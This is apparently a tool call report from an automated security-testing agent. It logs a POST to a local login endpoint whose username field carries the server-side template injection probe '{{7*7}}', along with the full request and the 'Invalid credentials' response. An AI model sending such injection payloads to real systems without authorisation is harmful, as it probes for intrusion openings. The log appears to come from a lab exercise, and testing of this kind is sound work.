# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssti_probe_username_field
- **Call ID**: 3JTo2x6ZnCA7PO2s9m7DZrB2df2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username={{7*7}}&password=test&role=employee
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (298 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

username=%7B%7B7%2A7%7D%7D&password=test&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 596ns, connect: 277.478µs, server: 4.976486ms, total: 16.054423ms
[info] response: HTTP/1.1 200 OK (body size: 113)
[info] request packet [size:298] saved to /home/djx/yakit-projects/temp/http-request-2958034510.txt
[info] response packet [size:279] saved to /home/djx/yakit-projects/temp/http-response-3596095528.txt
[info] response packet (279 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:16:55 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
